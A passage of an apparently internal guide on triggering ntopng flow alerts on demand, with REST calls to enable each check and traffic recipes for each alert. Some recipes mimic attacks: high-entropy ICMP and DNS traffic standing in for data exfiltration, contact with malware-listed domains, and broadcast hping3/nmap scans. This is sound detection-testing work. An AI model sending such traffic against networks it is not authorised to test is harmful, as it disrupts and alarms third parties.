# Triggering ntopng Flow Alerts on Demand

How to make ntopng raise each flow alert when you want it: for demos, tests, SOC training or to check a
deployment. Each section gives the exact trigger condition (read from the code), the REST calls to enable
only that check, and a recipe (curl, dig, nmap, openssl, nc... or a pcap) that generates it.

Only flow checks are covered for now. Not part of the published user guide.

## Setup {#setup}

Run the commands from a host whose traffic ntopng sees (on the monitored interface, a SPAN/mirror port,
or the ntopng host itself). Set these variables once; never write the password in scripts you share:

```bash
export NTOP=http://<ntopng-host>:3000      # ntopng URL
export NTOP_USER=admin                     # administrator, or a user with the "checks" capability
read -rs NTOP_PASS; export NTOP_PASS       # type the password (not echoed)
export IFID=0                              # interface id ntopng monitors (see the interface menu)
```

All the REST calls below use HTTP Basic authentication (`-u "$NTOP_USER:$NTOP_PASS"`).

### 1. Save the current check configuration {#save}

```bash
curl -s -u "$NTOP_USER:$NTOP_PASS" "$NTOP/lua/rest/v2/export/checks/config.lua?download=1" -o checks-backup.json
```

### 2. Disable every flow check {#disable-all}

```bash
KEYS=$(curl -s -u "$NTOP_USER:$NTOP_PASS" \
  "$NTOP/lua/rest/v2/get/checks/list.lua?check_subdir=flow&ifid=$IFID&status=enabled" \
  | jq -c '[.rsp[].key]')
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode "script_keys=$KEYS" -d 'enabled=false'
```

### 3. Enable (and configure) the check you want {#enable-one}

Each section below gives the `toggle/checks/batch.lua` call (with `enabled=true`) and, when the check has
parameters, a `set/checks/check_config.lua` call that sets values making it fire easily:

```bash
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/set/checks/check_config.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_key=<key>' \
  --data-urlencode 'JSON={"all":{"enabled":true,"script_conf":{ ... }}}'
```

Read the current configuration of a check (useful to see the parameter names):

```bash
curl -s -u "$NTOP_USER:$NTOP_PASS" \
  "$NTOP/lua/rest/v2/get/checks/check_config.lua?check_subdir=flow&script_key=<key>"
```

### 4. See the alert {#see-alert}

In the GUI: **Alerts › Explorer**, **Flow** tab. With the REST API (last 10 minutes):

```bash
curl -s -u "$NTOP_USER:$NTOP_PASS" \
  "$NTOP/lua/rest/v2/get/flow/alert/list.lua?ifid=$IFID&epoch_begin=$(( $(date +%s) - 600 ))&epoch_end=$(date +%s)" \
  | jq '.rsp.records[] | {alert: .msg, client: .cli_ip.value, server: .srv_ip.value}'
```

Flow checks run while the flow is active and when it ends: most alerts appear within seconds, some only
when the flow is over (idle timeout, about 1 minute). A check excluded for that host or domain
(**Settings › Behavioural Check Exclusions**) never fires.

### 5. Restore the configuration {#restore}

```bash
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/import/checks/config.lua" \
  --data-urlencode "JSON@checks-backup.json"
```

### Replaying a pcap {#pcap}

Many checks need traffic that is hard to produce by hand (malware, exploits, obsolete protocols). The nDPI
test suite has a pcap for each flow risk: `nDPI/tests/cfgs/default/pcap/`, and the risks each pcap raises
are listed in `nDPI/tests/cfgs/default/result/<pcap>.out`. Replay one toward the monitored interface, or
start a separate ntopng on the file:

```bash
sudo tcpreplay -i <monitored-iface> nDPI/tests/cfgs/default/pcap/<file>.pcap
ntopng -i nDPI/tests/cfgs/default/pcap/<file>.pcap      # offline analysis of the file
```

# Flow Alerts {#flow-alerts}

## ACL Violation (ICMP/TCP/UDP) (`access_control_list`)

**Condition:** TCP/UDP/ICMP flow that matches no allowed rule of the Access Control List (when the ACL has a host list, flows with no listed host are skipped); checked at protocol detection and at flow end. Not evaluated in AS mode.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["access_control_list"]' -d 'enabled=true'
```
No parameters. Requires Enterprise L. First add one allow rule in `/lua/pro/admin/access_control_list.lua` (for example a rule for one host pair).

**Generate it:** From a local host in the ACL, open a connection that no rule allows, for example `nc -zv <remote-ip> 8080` or `ping -c 3 <remote-ip>`; the client or server must be a host listed in the ACL.

**Check:** Alerts › Explorer › Flow, alert "ACL Violation (ICMP/TCP/UDP)"; at protocol detection (seconds) or at flow end.

## Binary App/.exe Transfer (`binary_application_transfer`)

**Condition:** nDPI flow risk `NDPI_BINARY_APPLICATION_TRANSFER`: ELF/PE header in the payload, executable bytes/MIME/file name in an HTTP transfer, or an executable file extension over SMB. Excluded: HTTP from `*.windowsupdate.com`, `*.microsoft.com`, `*.office365.com`, `*.windows.com`.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["binary_application_transfer"]' -d 'enabled=true'
```
No parameters.

**Generate it:** Download an executable over plain HTTP from the monitored host: `curl -s -o /dev/null http://<server>/file.exe` (the server must send an `MZ` or ELF file, or `Content-Disposition: attachment; filename=x.exe`). Quick local test: `python3 -m http.server 8000` on a second host holding a copy of `/bin/ls`, then `curl -o /dev/null http://<that-host>:8000/ls`. Pcap options: `/home/biscosi/nDPI/tests/cfgs/default/pcap/elf.pcap`, `/home/biscosi/nDPI/tests/cfgs/default/pcap/portable_executable.pcap`, `/home/biscosi/nDPI/tests/cfgs/default/pcap/exe_download.pcap`, replayed with `tcpreplay -i <iface> <pcap>` or read with `ntopng -i <pcap>`.

**Check:** Alerts › Explorer › Flow, alert "Binary App/.exe Transfer"; within seconds of the first bytes of the file.

## Blacklisted Flow (`blacklisted`)

**Condition:** When the protocol is detected, nDPI category is Malware and neither client nor server host is blacklisted by IP.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["blacklisted"]' -d 'enabled=true'
```
No parameters.

**Generate it:** Contact a domain that is in the Malware category of the nDPI domain lists and whose IP is not in an enabled IP blacklist, from a local host: `curl -sk https://<malware-domain>/ -o /dev/null` (use a domain of a loaded malware list; do not visit unknown malware sites from a production machine). Pcap option: `/home/biscosi/nDPI/tests/cfgs/default/pcap/malware.pcap` (flow 192.168.7.7 -> 67.215.92.210:443 has category Malware), via `tcpreplay -i <iface> <pcap>` or `ntopng -i <pcap>`. The IP must not be on a loaded blacklist, otherwise the Client/Server Contact checks fire instead.

**Check:** Alerts › Explorer › Flow, alert "Blacklisted Flow"; within seconds of protocol detection.

## Blacklisted Client Contact (`blacklisted_client_contact`)

**Condition:** Remote-to-local flow whose client is a blacklisted host and the server answered (TCP: three-way handshake completed; other: at least one server-to-client packet). Checked at protocol detection.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["blacklisted_client_contact"]' -d 'enabled=true'
```
No parameters. At least one blacklist must be enabled (Settings › Blacklists) and contain the attacking IP.

**Generate it:** Put the IP of a remote test machine you control in a custom blacklist (Settings › Blacklists), wait for the reload, then from that machine connect to a listening local host: on the local host `nc -l 8080`, on the remote machine `nc <local-ip> 8080`. The server must answer, so keep the port open.

**Check:** Alerts › Explorer › Flow, alert "Blacklisted Client Contact"; right after the handshake. The blacklist reload can take a few minutes.

## Blacklisted Server Contact (`blacklisted_server_contact`)

**Condition:** Local-to-remote flow whose server is a blacklisted host (no answer needed). Checked at protocol detection; ICMP gets the lowest score.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["blacklisted_server_contact"]' -d 'enabled=true'
```
No parameters. At least one blacklist must be enabled (Settings › Blacklists) and contain the server IP.

**Generate it:** From a local host contact an IP that is in a loaded blacklist (or add the IP of a test server to a custom blacklist): `curl -m 3 http://<blacklisted-ip>/`, `nc -zv -w 3 <blacklisted-ip> 80` or `ping -c 2 <blacklisted-ip>`.

**Check:** Alerts › Explorer › Flow, alert "Blacklisted Server Contact"; within seconds of the first packet (blacklist reload can take minutes).

## Broadcast Non-UDP Traffic (`broadcast_non_udp_traffic`)

**Condition:** At the first packet of a non-UDP flow, the destination IP is a broadcast address or the destination MAC is the broadcast MAC.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["broadcast_non_udp_traffic"]' -d 'enabled=true'
```
No parameters.

**Generate it:** From a host on the monitored LAN: `ping -b -c 3 <subnet-broadcast>` (for example `ping -b -c 3 192.168.1.255`; ICMP is not UDP), or `hping3 -S -p 80 -c 3 <subnet-broadcast>` for TCP. `nmap -sS -p 80 <subnet-broadcast>` also works.

**Check:** Alerts › Explorer › Flow, alert "Broadcast Non-UDP Traffic"; immediately (first packet).

## TCP With No Answer (`connection_failed`)

**Condition:** TCP flow where the client sent a SYN and the server sent 0 bytes; checked at each periodic update and at flow end.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["connection_failed"]' -d 'enabled=true'
```
No parameters. Requires Professional or higher.

**Generate it:** From a local host connect to a closed/filtered port of a host that stays silent (a firewall DROP, not a reset): `nc -zv -w 3 <silent-host> 9` or `hping3 -S -p 9 -c 3 <silent-host>`. A closed port that answers RST still sends packets, but those carry no bytes, so it can fire too; a DROP rule is the surest.

**Check:** Alerts › Explorer › Flow, alert "No Answer" (TCP No Answer); at the next periodic update (some seconds) or flow end (idle timeout, about 1 minute).

## Blacklisted Country (`country_check`)

**Condition:** At protocol detection, client or server country (GeoIP) is in the configured list; nothing happens while the list is empty.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["country_check"]' -d 'enabled=true'
```
Set the list to the country of the host you will contact (two-letter code):
```bash
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/set/checks/check_config.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_key=country_check' \
  --data-urlencode 'JSON={"all":{"enabled":true,"script_conf":{"items":["US"]}}}'
```

**Generate it:** From a local host contact a public server located in the listed country, for example `curl -s -o /dev/null https://example.com/` when `US` is listed (check the GeoIP country of the server in the host page).

**Check:** Alerts › Explorer › Flow, alert "Blacklisted Country"; within seconds of protocol detection. Needs the GeoIP database loaded.

## Flow User Check Script (`custom_lua_script`)

**Condition:** A script in the custom flows directory (`/etc/ntopng/custom_checks/flows/*.lua`) matches the flow (its `filter`/`exclude`) and its `check(flow)` calls `flow.triggerAlert("message")`.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["custom_lua_script"]' -d 'enabled=true'
```
No parameters. Create a script that fires on every TCP flow to port 80 and restart/reload ntopng:
```bash
sudo mkdir -p /etc/ntopng/custom_checks/flows
sudo tee /etc/ntopng/custom_checks/flows/demo.lua >/dev/null <<'LUA'
return {
  title = "Demo", score = 50, hooks = { "detected" },
  filter = { l4_proto = { "TCP" }, srv_port = { 80 } },
  check = function(flow) flow.triggerAlert("demo script matched") end,
}
LUA
```

**Generate it:** `curl -s -o /dev/null http://<any-web-server>/` from a monitored host.

**Check:** Alerts › Explorer › Flow, alert "Custom Script" with the message of the script; within seconds.

## ICMP Data Exfiltration (`data_exfiltration`)

**Condition:** ICMP flow, at periodic update: echo payload > 128 bytes (ICMPv4) or > 256 (ICMPv6), or any non-echo ICMP type, or > 1 MB payload; and ICMP payload entropy > 0.5.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["data_exfiltration"]' -d 'enabled=true'
```
No parameters. Requires Enterprise M and a packet interface.

**Generate it:** From a local host send large ICMP packets with random payload to a remote host: `sudo hping3 --icmp -d 1000 --file /dev/urandom -c 20 -i u200000 <remote-ip>` (repeated identical payloads such as plain `ping -s 1000` are ignored when entropy is low). Pcap option: `/home/biscosi/nDPI/tests/cfgs/default/pcap/icmp-tunnel.pcap`, via `tcpreplay -i <iface> <pcap>` or `ntopng -i <pcap>`.

**Check:** Alerts › Explorer › Flow, alert "ICMP Data Exfiltration"; at the next periodic update (some seconds into the flow).

## Susp. Device Protocol (`device_protocol_not_allowed`)

**Condition:** At protocol detection, the application protocol is not allowed for the client device type, or for the server device (only if the server answered).

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["device_protocol_not_allowed"]' -d 'enabled=true'
```
No parameters. Define a rule first in Allowed Applications (`/lua/admin/edit_device_protocols.lua`): for example forbid HTTP for a device type, then make sure the test host has that type.

**Generate it:** From the host whose device type forbids it, generate the forbidden application, for example `curl -s -o /dev/null http://example.com/` when HTTP is not allowed.

**Check:** Alerts › Explorer › Flow, alert "Susp. Device Protocol"; within seconds of protocol detection.

## DNS Data Exfiltration (`dns_data_exfiltration`)

**Condition:** DNS flow over UDP with more than 10 packets in total (both directions), checked at periodic update and at flow end.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["dns_data_exfiltration"]' -d 'enabled=true'
```
No parameters. Requires Enterprise M and a packet interface.

**Generate it:** Send more than 10 DNS packets from the same source port so they fall in one UDP flow: `for i in $(seq 1 12); do dig @<dns-server> -b <local-ip>#40000 +short +tries=1 x$i.example.com; done` (`<local-ip>` is the IP of the sending host; the answers add packets). Pcap option: `/home/biscosi/nDPI/tests/cfgs/default/pcap/dns_exfiltration.pcap`, via `tcpreplay -i <iface> <pcap>` or `ntopng -i <pcap>`.

**Check:** Alerts › Explorer › Flow, alert "DNS Data Exfiltration"; at the next periodic update or flow end.

## Elephant Flows (`elephant_flows`)

**Condition:** Local-to-remote or remote-to-local flow where bytes local-to-remote reach `l2r_bytes_value`, or bytes remote-to-local reach `r2l_bytes_value`; excluded by default: Data Transfer, Cloud, Software Update, Streaming, VPN. Checked at periodic update and flow end.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["elephant_flows"]' -d 'enabled=true'
```
Requires Professional or higher. Lower both thresholds to 1 MB (1048576) and remove the category exceptions:
```bash
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/set/checks/check_config.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_key=elephant_flows' \
  --data-urlencode 'JSON={"all":{"enabled":true,"script_conf":{"l2r_bytes_value":1048576,"r2l_bytes_value":1048576,"items":[]}}}'
```

**Generate it:** From a local host move more than 1 MB with a remote host over a protocol not in the excluded categories, for example `dd if=/dev/zero bs=1M count=5 | nc <remote-ip> 9999` (listener `nc -l 9999 >/dev/null` on the remote side), or `curl -o /dev/null http://<remote-server>/<big-file>`. Streaming, cloud and software-update applications are excluded by default.

**Check:** Alerts › Explorer › Flow, alert "Elephant Flow"; at the next periodic update after the threshold is crossed (some seconds).

## External Alert (`external_alert_check`)

**Condition:** The flow has an external alert attached by a collector (for example Suricata alerts received through Syslog or sent in ZMQ records); checked at protocol detection and flow end.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["external_alert_check"]' -d 'enabled=true'
```
No parameters. The external source must be configured (for example the Suricata syslog source) so ntopng receives alerts.

**Generate it:** Trigger a Suricata rule on the sensor that feeds ntopng, for example `curl -s http://testmynids.org/uid/index.html -o /dev/null` (Suricata ET GPL rule) from a monitored host, and make sure the Suricata EVE alerts reach ntopng.

**Check:** Alerts › Explorer › Flow, alert "External Alert" with scope, message and maker; within seconds of the Suricata alert.

## Host Policy (`host_policy`)

**Condition:** A Network Policy exists; at protocol detection, the client is not whitelisted and the server is not whitelisted, and the client is Restricted talking to a public IP or a Core host, or the client is Core talking to a non-whitelisted server. Ignored: ICMP other than echo request, RST-reset TCP, flows without client bytes.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["host_policy"]' -d 'enabled=true'
```
No parameters. Requires Enterprise L (C++ check). First configure the host classes in Network Policy (`/lua/admin/network_configuration.lua?page=policy`): mark the test host as Restricted.

**Generate it:** From the Restricted host, connect to a public server not whitelisted: `curl -s -o /dev/null http://example.com/` or `ping -c 2 8.8.8.8`.

**Check:** Alerts › Explorer › Flow, alert "Host Policy"; within seconds of protocol detection.

## IEC Invalid Command Transition (`iec_invalid_command_transition`)

**Condition:** IEC 60870-5-104 flow (TCP port 2404): more than 20 measure-to-command, or more than 20 command-to-measure, or more than 5 command-to-command transitions between consecutive I-frame TypeIDs, once per flow. Measure = TypeID <= 40 or 70; command = 45-64 or 100-107.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["iec_invalid_command_transition"]' -d 'enabled=true'
```
No parameters. Packet interface only. Warning: the Lua definition sets Redis key `..._command_transition_enable` while the C++ code reads `..._command_transition_enabled`; if no alert appears, set it by hand: `redis-cli set ntopng.checks.iec104_invalid_command_transition_enabled 1` (not verified).

**Generate it:** Needs real IEC 104 traffic with many command/measure alternations; there is no simple CLI recipe. Pcap options: `/home/biscosi/nDPI/tests/cfgs/default/pcap/IEC104.pcap` or `/home/biscosi/nDPI/tests/cfgs/default/pcap/iec60780-5-104.pcap`, read with `ntopng -i <pcap>` or replayed with `tcpreplay -i <iface> <pcap>`; they may not contain enough command transitions to fire the alert.

**Check:** Alerts › Explorer › Flow, alert "IEC104 Invalid Command Transition"; while the packets are processed.


## IEC Invalid Transition (`iec_invalid_transition`)

**Condition:** Packet interface, IEC 60870-5-104 flow, a new pair of consecutive I-frame TypeIDs appears after the flow is older than the IEC60870 Learning Period (default 6 h, min 1 h).

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["iec_invalid_transition"]' -d 'enabled=true'
```

**Generate it:** Needs a pcap, packet interface only. Set Settings › Preferences › OT Protocols › IEC60870 Learning Period to the minimum (1 hour) and use a pcap longer than that with a new TypeID pair after the first hour. nDPI test pcaps with IEC 104 traffic: `/home/biscosi/nDPI/tests/cfgs/default/pcap/IEC104.pcap` and `/home/biscosi/nDPI/tests/cfgs/default/pcap/iec60780-5-104.pcap`. Replay with `tcpreplay -i <iface> <pcap>` or read with `ntopng -i <pcap>`. Not verified: whether these pcaps last long enough or contain a new transition after one hour (the flow duration is the pcap time).

**Check:** Alerts › Explorer › Flow, alert "IEC Invalid Transition". Raised in the packet that carries the new transition.

## IEC Unexpected TypeID (`iec_unexpected_type_id`)

**Condition:** Packet interface, IEC 60870-5-104 I-frame with a TypeID (0-127) not in the allowed list. Every such message alerts.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["iec_unexpected_type_id"]' -d 'enabled=true'
```
Make it fire easily:
```bash
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/set/checks/check_config.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_key=iec_unexpected_type_id' \
  --data-urlencode 'JSON={"all":{"enabled":true,"script_conf":{"items":[1]}}}'
```

**Generate it:** Allow only TypeID 1 (above) and replay an IEC 104 pcap: any other TypeID alerts at once. Pcaps: `/home/biscosi/nDPI/tests/cfgs/default/pcap/IEC104.pcap`, `/home/biscosi/nDPI/tests/cfgs/default/pcap/iec60780-5-104.pcap`. Replay with `tcpreplay -i <iface> <pcap>` or read with `ntopng -i <pcap>`.

**Check:** Alerts › Explorer › Flow, alert "IEC Unexpected TypeID", a few seconds after the packet.

## Invalid DNS Query (`invalid_dns_query`)

**Condition:** DNS flow whose query has invalid characters (nDPI risk) or is longer than 96 characters, and is not in the excluded domains. Needs Enterprise M.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["invalid_dns_query"]' -d 'enabled=true'
```
Make it fire easily:
```bash
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/set/checks/check_config.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_key=invalid_dns_query' \
  --data-urlencode 'JSON={"all":{"enabled":true,"script_conf":{"items":[]}}}'
```

**Generate it:** From a host monitored by ntopng (the client must be the monitored side):
```bash
# name longer than 96 chars (3 labels of 60 chars, each label is valid)
L=$(printf 'a%.0s' $(seq 60)); dig +time=1 +tries=1 "$L.$L.$L.example.com" @8.8.8.8
```
Pcap alternative (invalid characters): `/home/biscosi/nDPI/tests/cfgs/default/pcap/dns-invalid-chars.pcap`. Replay with `tcpreplay -i <iface> <pcap>` or read with `ntopng -i <pcap>`.

**Check:** Alerts › Explorer › Flow, alert "Invalid DNS Query", within seconds (raised when the protocol is detected). If dig refuses the long name, rely on the pcap.

## Known Proto on Non Std Port (`known_proto_on_non_std_port`)

**Condition:** nDPI detects an application by content on a port that is not one of its default ports (for example HTTP on 8099).

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["known_proto_on_non_std_port"]' -d 'enabled=true'
```

**Generate it:** Local or remote side can be monitored. On a remote host run `python3 -m http.server 8099`, then from the monitored host:
```bash
curl -s http://REMOTE:8099/ -o /dev/null
```
Pcaps: `/home/biscosi/nDPI/tests/cfgs/default/pcap/1kxun.pcap` (HTTP on 8080 and 9099), `/home/biscosi/nDPI/tests/cfgs/default/pcap/KakaoTalk_talk.pcap`. Replay with `tcpreplay -i <iface> <pcap>` or read with `ntopng -i <pcap>`.

**Check:** Alerts › Explorer › Flow, alert "Known Proto on Non Std Port", within seconds.

## Service Map Lateral Movement Detection (`lateral_movement`)

**Condition:** Flow matching a Service Map entry with status "denied". Needs Enterprise L, traffic behaviour analysis enabled.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["lateral_movement"]' -d 'enabled=true'
```

**Generate it:** 1. Enable the traffic behaviour (Service Map) analysis in the preferences and let the Service Map learn (or set the post-learning status to deny). 2. Mark a service as denied in the Service Map page, or after learning make a host contact a service never seen, e.g. `nc -vz SERVER 8443` from a host that never used that port. How a service becomes "denied" is not documented in the check code: verify on the Service Map page that the entry shows as denied before expecting the alert. No pcap available.

**Check:** Alerts › Explorer › Flow, alert "Service Map Lateral Movement Detection". The Service Map entry is only updated at its periodic cycle, so allow a few minutes.

## Long Lived (`long_lived`)

**Condition:** Flow older than min_duration (default 12 h) at a periodic update or at flow end; server is a unicast address; category not VPN, Database, Remote Access, Streaming. Needs Pro.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["long_lived"]' -d 'enabled=true'
```
Make it fire easily:
```bash
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/set/checks/check_config.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_key=long_lived' \
  --data-urlencode 'JSON={"all":{"enabled":true,"script_conf":{"min_duration":60}}}'
```

**Generate it:** From the monitored host keep an idle TCP connection open longer than 60 s, on an uncategorized port (not SSH/VPN/DB):
```bash
# on REMOTE: nc -l 9100   (or: nc -l -p 9100)
( sleep 300 ) | nc REMOTE 9100
```
Keep it open for at least 2 minutes.

**Check:** Alerts › Explorer › Flow, alert "Long Lived". Raised at the first periodic flow update after the flow passes 60 s (up to a few minutes), or when the flow ends.

## Low Goodput Ratio (`low_goodput`)

**Condition:** Packet interface, TCP, handshake completed, more than 3 packets, goodput ratio of 60% or less, application not in the exclusion list (mDNS, ntop, Signal, QQ, IRC, Telnet, SSH, WhatsApp, Telegram, KakaoTalk, WeChat).

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["low_goodput"]' -d 'enabled=true'
```

**Generate it:** From the monitored host send tiny segments one at a time (TCP_NODELAY) to a remote listener on a plain port (on REMOTE: `nc -lk 9100 >/dev/null`):
```bash
python3 -c 'import socket,time;s=socket.create_connection(("REMOTE",9100));s.setsockopt(6,1,1)
for _ in range(200): s.send(b"x");time.sleep(0.05)'
```
Each 1-byte payload sits in a 54-byte frame (goodput about 2%). Avoid port 22/23 and other excluded applications.

**Check:** Alerts › Explorer › Flow, alert "Low Goodput Ratio" (shown as "Low goodput ratio"). Raised at the next periodic update or when the flow ends, so close the connection to get it quickly.

## ModbusTCP Invalid Transition (`modbus_invalid_transition`)

**Condition:** Packet interface, Enterprise L, Modbus/TCP flow (DPI confidence), a new pair of consecutive function codes after the flow is older than the ModbusTCP Learning Period (default 6 h, min 1 h).

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["modbus_invalid_transition"]' -d 'enabled=true'
```

**Generate it:** Needs a pcap. Set Settings › Preferences › OT Protocols › ModbusTCP Learning Period to the minimum (1 hour) and use a pcap longer than that with a new function code pair after the first hour. nDPI Modbus pcaps: `/home/biscosi/nDPI/tests/cfgs/default/pcap/modbus.pcap`, `/home/biscosi/nDPI/tests/cfgs/default/pcap/umas.pcap`. Replay with `tcpreplay -i <iface> <pcap>` or read with `ntopng -i <pcap>`. Not verified: whether they contain a new transition after one hour.

**Check:** Alerts › Explorer › Flow, alert "ModbusTCP Invalid Transition".

## ModbusTCP Too Many Exceptions (`modbus_too_many_exceptions`)

**Condition:** Packet interface, Enterprise L, Modbus/TCP flow where the count of exception responses (function code with high bit set) reaches exactly the threshold (default 5, alerts once per flow).

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["modbus_too_many_exceptions"]' -d 'enabled=true'
```
Make it fire easily:
```bash
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/set/checks/check_config.lua" \
